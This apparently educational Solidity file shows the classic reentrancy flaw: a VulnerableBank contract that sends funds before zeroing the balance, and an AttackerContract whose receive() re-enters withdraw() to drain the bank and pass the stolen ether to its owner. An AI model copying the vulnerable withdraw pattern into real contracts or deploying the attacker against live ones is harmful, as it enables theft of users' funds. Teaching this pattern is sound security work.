// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

/**
 * @title VulnerableBank
 * @notice DO NOT USE - Example of vulnerable code for educational purposes
 * @dev This demonstrates the classic reentrancy vulnerability pattern
 */
contract VulnerableBank {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    // VULNERABLE: External call before state update
    function withdraw() external {
        uint256 amount = balances[msg.sender];
        require(amount > 0, "No balance");
        
        // DANGER: External call BEFORE state update
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success, "Transfer failed");
        
        // State update happens AFTER external call (TOO LATE!)
        balances[msg.sender] = 0;
    }
}

/**
 * @title AttackerContract
 * @notice Example attacker contract exploiting reentrancy
 */
contract AttackerContract {
    VulnerableBank public target;
    address public owner;
    
    constructor(address _target) {
        target = VulnerableBank(_target);
        owner = msg.sender;
    }
    
    // Attack function
    function attack() external payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }
    
    // Fallback function that re-enters
    receive() external payable {
        if (address(target).balance > 0) {
            target.withdraw(); // Re-enter!
        }
    }
    
    function withdrawStolen() external {
        require(msg.sender == owner, "Only owner");
        payable(owner).transfer(address(this).balance);
    }
}
